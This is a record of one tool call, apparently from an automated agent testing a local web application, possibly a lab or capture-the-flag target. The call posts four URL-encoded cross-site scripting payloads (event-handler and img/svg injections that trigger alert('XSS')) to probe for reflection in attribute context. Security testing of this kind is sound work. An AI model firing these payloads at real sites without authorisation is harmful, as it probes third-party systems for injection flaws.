# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 4 HTML attribute payloads to confirm no attribute-context reflection","directly_call_identifier":"post_page_attr_payloads_packet","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":4,"delay-seconds":0,"https":"auto","max-body-size":1024,"packet":"POST /page HTTP/1.1\nHost: 127.0.0.1:32781\nContent-Type: application/x-www-form-urlencoded\n\nsolution={{PATH}}","paths":"%22%20onfocus%3Dalert%28%27XSS%27%29%20autofocus%20x%3D%22\n%22%20onmouseover%3Dalert%28%27XSS%27%29%20x%3D%22\n%27%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E\n%22%3E%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E","redirect-times":0,"timeout":10}}
```

